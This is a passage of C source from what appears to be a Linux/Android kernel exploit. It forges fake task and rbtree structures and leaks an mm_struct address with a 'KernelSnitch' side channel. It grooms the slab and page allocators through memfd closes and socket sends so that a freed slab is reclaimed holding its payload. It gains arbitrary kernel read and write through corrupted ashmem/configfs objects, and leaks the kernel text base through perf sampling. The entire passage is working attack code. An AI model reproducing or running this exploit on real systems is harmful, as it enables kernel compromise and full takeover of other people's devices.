       * fake_w0 and spin the full 1024-round loop, ending in -EDEADLK whose
       * cleanup chain re-enters the mutated fake rbtree. */
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_BLOCKED_ON_OFF, 0);
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF,
            fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08,
            fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
    } else {
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF,
            fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08,
            fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_BLOCKED_ON_OFF, 0);
    }
    put64(p, FAKE_TASK_OFF + FAKE_TASK_TASK_GROUP_OFF, task_group);
    put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_TOP_TASK_OFF, pi_top_task);

    put64(p, RIGHT_OFF + 0x00, fake_parent);
    put64(p, RIGHT_OFF + 0x08, 0);
    put64(p, RIGHT_OFF + 0x10, 0);

    put64(p, LEFT_OFF + 0x00, fake_parent);
    put64(p, LEFT_OFF + 0x08, 0);
    put64(p, LEFT_OFF + 0x10, 0);

    if (payload_mode == PAGE_PAYLOAD_FOPS) {
      put_fake_fops_table(p, FOPS_TABLE_OFF);
    }
  }
  return 1;
}

uintptr_t prepare_kernel_page(int payload_mode) {
  close_reclaim_sockets();
  size_t mm_struct_sz = runtime_mm_struct_sz();
  mm_objs_per_slab = MM_SLAB_SIZE / mm_struct_sz;
  size_t drain_pushes = runtime_drain_pushes();
  pr_info("prepare_kernel_page payload=%d mm_struct_sz=%#zx "
          "mm_objs_per_slab=%zu slab_size=%#zx drain_pushes=%zu\n",
          payload_mode, mm_struct_sz, mm_objs_per_slab, (size_t)MM_SLAB_SIZE,
          drain_pushes);
  prepare_ctxs();

  skb_buf = malloc(SKB_SEND_SIZE);
  memset(skb_buf, 0x41, SKB_SEND_SIZE);

  ks = setup_kernelsnitch_runtime();
  if (!leak_gate) {
    leak_gate = SYSCHK(mmap(0, 4096, PROT_READ | PROT_WRITE,
                            MAP_SHARED | MAP_ANONYMOUS, -1, 0));
  }
  *leak_gate = 0;
  slab_debug("start");

  /* Allocation run, strictly consecutive on CPU0: pre (O-1), leaked child,
   * post (O), then the drain material. Every object of the slab that holds
   * the leaked mm_struct is therefore one of our pre/post allocations.
   * The leaked child sleeps on leak_gate during the whole run. */
  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    pre_ctx.childs[i] = clone_child();
  }
  child_leak = clone_leak_child();
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    post_ctx.childs[i] = clone_child();
  }

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    pre_ctx.memfds[i] = open_memfd(pre_ctx.childs[i]);
  }
  memfd_leak = open_memfd(child_leak);
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    post_ctx.memfds[i] = open_memfd(post_ctx.childs[i]);
  }

  for (size_t i = 0; i < drain_ctx.mm_cnt; i++) {
    drain_ctx.childs[i] = clone_child();
    drain_ctx.memfds[i] = open_memfd(drain_ctx.childs[i]);
    kill_child(drain_ctx.childs[i]);
    drain_ctx.childs[i] = 0;
  }

  slab_debug("alloc");
  *leak_gate = 1; /* allocation run done: let child_leak measure now */
  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    kill_child(pre_ctx.childs[i]);
  }
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    kill_child(post_ctx.childs[i]);
  }
  SYSCHK(waitpid(child_leak, NULL, 0));

  if (!kernelsnitch_found_collisions(ks)) {
    pr_warning("KernelSnitch collision finding failed\n");
    cleanup_kernelsnitch();
    cleanup_page_prepare_state();
    return 0;
  }

  /* Run KernelSnitch with the leak slab still full (pre+leak+post alive via
   * memfd), then tear it down immediately: no 64 GiB mappings/times stay
   * alive through the reclaim critical section. */
  run_kernelsnitch_bruteforce();
  uintptr_t leaked = cleanup_kernelsnitch();
  if (leaked == (uintptr_t)-1 || leaked == 0) {
    pr_warning("KernelSnitch mm_struct leak failed\n");
    cleanup_page_prepare_state();
    return 0;
  }

  uintptr_t base = leaked & ~(MM_SLAB_SIZE - 1);
  if (!prepare_skb_payload(base, payload_mode)) {
    cleanup_page_prepare_state();
    return 0;
  }

  int dbg = getenv("RECLAIM_DEBUG") && getenv("RECLAIM_DEBUG")[0] &&
            strcmp(getenv("RECLAIM_DEBUG"), "0") != 0;
  int slab_gate = env_flag_default("RECLAIM_SLAB_GATE", 0);
  int gate_fail = 0;
  struct slab_counts gate_before;
  memset(&gate_before, 0, sizeof(gate_before));

  /* Create the reclaim socketpairs and the prefill pair while the leak slab
   * is still full in mm_cachep: the reclaim pairs carry the payload skbs
   * after close(memfd_leak); prefill_sv only drains the CPU0 kmalloc-4k pool
   * before the critical closes. */
  for (int p = 0; p < RECLAIM_SV_PAIRS; p++) {
    open_reclaim_socketpair(reclaim_sv[p]);
  }
  open_reclaim_socketpair(prefill_sv);

  struct iovec iov;
  memset(&iov, 0, sizeof(iov));
  iov.iov_base = skb_buf;
  iov.iov_len = SKB_SEND_SIZE;

  struct msghdr msg;
  memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov;
  msg.msg_iovlen = 1;

  size_t sends = runtime_reclaim_sends();
  size_t prefill = runtime_reclaim_prefill();
  size_t prefill_ok = 0, sends_ok = 0;

  pin_to_core(CORE);

  /* Drain the CPU0 kmalloc-4k free pool (freelist + partial) while the leak
   * slab still belongs to mm_cachep, so the first new_slab after the critical
   * close happens within the first few reclaim sends. */
  for (size_t i = 0; i < prefill; i++) {
    if (sendmsg(prefill_sv[0], &msg, MSG_DONTWAIT) <= 0) {
      break;
    }
    prefill_ok++;
  }

  if (slab_gate) {
    read_slab_counts(&gate_before);
    if (!gate_before.ok) {
      slab_gate = 0;
    }
  }

  /* Critical section, pinned to CPU0: no logs, yields, slab_debug or other
   * I/O between the first sibling close and the last reclaim send. */
  /* 1) Free the slab siblings of the leaked mm_struct: pre/post cover every
   * object of its slab except the leaked one. The first sibling free on the
   * full slab freezes it and pushes it onto this CPU's partial list. */
  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    SYSCHK(close(pre_ctx.memfds[i]));
    pre_ctx.memfds[i] = -1;
  }
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    SYSCHK(close(post_ctx.memfds[i]));
    post_ctx.memfds[i] = -1;
  }

  /* 2) Order B: push the drain slabs while the leaked object is still alive,
   * so unfreeze_partials() moves the target slab (inuse=1, thawed) to the
   * node partial list; the next close (memfd_leak) hits the uncongeled
   * partial slab and takes slab_empty -> discard_slab -> __free_pages(3). */
  for (size_t i = 1; i <= drain_pushes; i++) {
    size_t idx = i * mm_objs_per_slab;
    if (idx >= drain_ctx.mm_cnt) {
      break;
    }
    SYSCHK(close(drain_ctx.memfds[idx]));
    drain_ctx.memfds[idx] = -1;
  }

  /* 3) Discard the leaked mm_struct slab to buddy (order 3). */
  SYSCHK(close(memfd_leak));
  memfd_leak = -1;

  /* 4) kmalloc-4k new_slab takes the freed block and the following sends
   * turn its 8 pages into skb data holding the payload (page 0 = base).
   * Fill each reclaim socketpair until EAGAIN, then continue on the next
   * pair, up to the total sends budget. */
  for (int p = 0; p < RECLAIM_SV_PAIRS && sends_ok < sends; p++) {
    while (sends_ok < sends) {
      ssize_t sent = sendmsg(reclaim_sv[p][0], &msg, MSG_DONTWAIT);
      if (sent <= 0) {
        break;
      }
      sends_ok++;
    }
  }

  /* Fix B: if the freed block went to free_list[*][MOVABLE] (MOVABLE/CMA
   * pageblock), split it with anonymous MOVABLE pages and leave the payload
   * template in every page. Still pinned to CPU0. */
  reclaim_movable_spray();

  /* Post-reclaim diagnostics (outside the critical window). */
  if (slab_gate) {
    struct slab_counts after;
    read_slab_counts(&after);
    gate_fail = !(after.ok &&
                  after.mm_slabs + 1 == gate_before.mm_slabs &&
                  after.k4_slabs > gate_before.k4_slabs);
    pr_info("reclaim stage: slabinfo gate %s mm_slabs=%lu->%lu "
            "k4_slabs=%lu->%lu\n",
            gate_fail ? "FAIL" : "ok", gate_before.mm_slabs,
            after.mm_slabs, gate_before.k4_slabs, after.k4_slabs);
  }
  pr_info("reclaim stage: base=%016zx prefill=%zu/%zu sends=%zu/%zu\n",
          base, prefill_ok, prefill, sends_ok, sends);
  if (dbg) slab_debug("sends");

  /* prefill skbs carry the same payload template but were sent before
   * close(memfd_leak) while the block was still mm_cachep, so they cannot
   * hold base; close prefill now so its low fds cannot be clobbered by
   * pselect dup2 and its ~1 MB of skbs are released. */
  close_prefill_sockets();
  if (gate_fail) {
    pr_warning("reclaim stage: slabinfo gate failed; retrying prepare\n");
    close_reclaim_sockets();
  }

  close_ctx_memfds(&pre_ctx);
  close_ctx_memfds(&post_ctx);
  close_ctx_memfds(&drain_ctx);
  free_ctx_storage(&pre_ctx);
  free_ctx_storage(&post_ctx);
  free_ctx_storage(&drain_ctx);
  free(skb_buf);
  skb_buf = NULL;

  if (dbg) pr_info("reclaim stage: done base=%016zx\n", base);
  return gate_fail ? 0 : base;
}

uintptr_t prepare_good_kernel_page(int payload_mode) {
  int max_attempts = KERNEL_PAGE_SETUP_ATTEMPTS;
  if (payload_mode == PAGE_PAYLOAD_SLIDE) {
    max_attempts = SLIDE_KERNEL_PAGE_SETUP_ATTEMPTS;
  } else if (payload_mode == PAGE_PAYLOAD_FOPS) {
    max_attempts = FOPS_KERNEL_PAGE_SETUP_ATTEMPTS;
  }
  for (int attempt = 1; attempt <= max_attempts; attempt++) {
    uintptr_t base = prepare_kernel_page(payload_mode);
    if (base) {
      return base;
    }
    pr_warning("prepare_kernel_page retry %d/%d\n", attempt,
               max_attempts);
  }
  pr_warning("prepare_kernel_page did not find usable nonzero source pointers\n");
  return 0;
}

ssize_t configfs_write_once(int fd, uintptr_t target, const void *data, size_t len) {
  unsigned char blob[128];
  memset(blob, 0, sizeof(blob));
  put64(blob, CFG_BIN_BUFFER_OFF - ASHMEM_NAME_PREFIX_LEN, target);
  put32(blob, CFG_BIN_BUFFER_SIZE_OFF - ASHMEM_NAME_PREFIX_LEN, len);
  put32(blob, CFG_CB_MAX_SIZE_OFF - ASHMEM_NAME_PREFIX_LEN, 0);
  errno = 0;
  int set_ret = try_set_ashmem_name_blob(fd, blob, sizeof(blob));
  int set_errno = errno;
  if (set_ret != 0) {
    errno = set_errno;
    return -1;
  }

  errno = 0;
  ssize_t wr = pwrite(fd, data, len, 0);
  return wr;
}

ssize_t configfs_read_once(int fd, uintptr_t target, void *data, size_t len) {
  unsigned char blob[128];
  memset(blob, 0, sizeof(blob));
  off_t pos = (off_t)(ASHMEM_PREFIX_COUNT - len);
  uintptr_t page = target - (uintptr_t)pos;
  put64(blob, CFG_PAGE_OFF - ASHMEM_NAME_PREFIX_LEN, page);
  put32(blob, CFG_NEEDS_READ_FILL_OFF - ASHMEM_NAME_PREFIX_LEN, 0);
  errno = 0;
  int set_ret = try_set_ashmem_name_blob(fd, blob, sizeof(blob));
  int set_errno = errno;
  if (getenv("CFG_DEBUG")) {
    pr_info("cfg_read set_ret=%d set_errno=%d target=%016zx pos=%lld\n",
            set_ret, set_errno, (size_t)target, (long long)pos);
  }
  if (set_ret != 0) {
    errno = set_errno;
    return -1;
  }

  errno = 0;
  ssize_t rd = pread(fd, data, len, pos);
  if (getenv("CFG_DEBUG")) {
    pr_info("cfg_read pread rd=%zd errno=%d\n", rd, errno);
  }
  return rd;
}

int is_kernel_ptr(uintptr_t value) {
  return value >= 0xffff800000000000ULL;
}

int is_direct_ptr(uintptr_t value) {
  return value >= DIRECT_MAP_BASE && value < DIRECT_MAP_END;
}

uint64_t kernel_read64(int fd, uintptr_t target) {
  uint64_t value = 0;
  ssize_t n = kernel_read_data(fd, target, &value, sizeof(value));
  if (n != (ssize_t)sizeof(value)) {
    return 0;
  }
  return value;
}

ssize_t kernel_write_data(int fd, uintptr_t target, const void *data, size_t len) {
  return configfs_write_once(fd, target, data, len);
}

ssize_t kernel_read_data(int fd, uintptr_t target, void *data, size_t len) {
  return configfs_read_once(fd, target, data, len);
}

#define PERF_LEAK_ALIGN 0x200000ULL
#define PERF_LEAK_MMAP_PAGES 8

uint64_t perf_leak_text_base(void) {
  int pfd = open("/proc/sys/kernel/perf_event_paranoid", O_RDONLY | O_CLOEXEC);
  if (pfd >= 0) {
    char pbuf[16];
    ssize_t pn = read(pfd, pbuf, sizeof(pbuf) - 1);
    close(pfd);
    if (pn > 0) {
      pbuf[pn] = 0;
      if (atoi(pbuf) > 1) {
        pr_warning("perf text-base perf_event_paranoid too high\n");
        return 0;
      }
    }
  }

  struct perf_event_attr pe;
  memset(&pe, 0, sizeof(pe));
  pe.type = PERF_TYPE_SOFTWARE;
  pe.config = PERF_COUNT_SW_CPU_CLOCK;
  pe.size = sizeof(pe);
  pe.sample_period = 1;
  pe.sample_type = PERF_SAMPLE_IP;
  pe.exclude_user = 1;
  pe.exclude_hv = 1;
  pe.disabled = 1;
  pe.wakeup_events = 1;

  int fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
  if (fd < 0) {
    pe.sample_period = 100000;
    fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
  }
  if (fd < 0) {
    pr_warning("perf text-base perf_event_open errno=%d\n", errno);
    return 0;
  }

  size_t mmap_size = (size_t)(1 + PERF_LEAK_MMAP_PAGES) * (size_t)PAGE_SIZE;
  void *mmap_buf = mmap(NULL, mmap_size, PROT_READ | PROT_WRITE,
                         MAP_SHARED, fd, 0);
  if (mmap_buf == MAP_FAILED) {
    pr_warning("perf text-base mmap errno=%d\n", errno);
    close(fd);
    return 0;
  }

  struct perf_event_mmap_page *header =
      (struct perf_event_mmap_page *)mmap_buf;
  uint64_t min_kip = ~(uint64_t)0;
  int kernel_samples = 0;

  ioctl(fd, PERF_EVENT_IOC_RESET, 0);
  ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);

  for (volatile long i = 0; i < 500000; i++) {
    if ((i % 10000) == 0) {
      sched_yield();
    }
  }

  ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);

  uint64_t data_tail = header->data_tail;
  uint64_t data_head = header->data_head;
  __sync_synchronize();
  uint64_t data_size = (uint64_t)PERF_LEAK_MMAP_PAGES * (uint64_t)PAGE_SIZE;
  uint8_t *base = (uint8_t *)mmap_buf + PAGE_SIZE;

  while (data_tail < data_head) {
    struct perf_event_header *ev =
        (struct perf_event_header *)(base + (data_tail % data_size));
    if (ev->size == 0) {
      break;
    }
    if (data_tail + ev->size > data_head) {
      break;
    }
    if (ev->type == PERF_RECORD_SAMPLE &&
        (ev->misc & PERF_RECORD_MISC_KERNEL)) {
      uint64_t ip = *(uint64_t *)((uint8_t *)ev + sizeof(*ev));
      if (ip >= KIMAGE_TEXT_BASE && ip < min_kip) {
        min_kip = ip;
      }
      kernel_samples++;
    }
    data_tail += ev->size;
  }
  header->data_tail = data_tail;

  munmap(mmap_buf, mmap_size);
  close(fd);

  if (kernel_samples == 0 || min_kip == ~(uint64_t)0) {
    pr_warning("perf text-base no kernel samples collected\n");
    return 0;
  }

  uint64_t text_base =
      (min_kip & ~(PERF_LEAK_ALIGN - 1)) + P0_KERNEL_PHYS_DELTA;
  if (text_base < KIMAGE_TEXT_BASE) {
    pr_warning("perf text-base out of range: %016llx\n",
               (unsigned long long)text_base);
    return 0;
  }
  pr_success("perf text-base pid=%d samples=%d min_kip=%016llx "
             "text_base=%016llx\n",
             getpid(), kernel_samples, (unsigned long long)min_kip,
             (unsigned long long)text_base);
  return text_base;
}
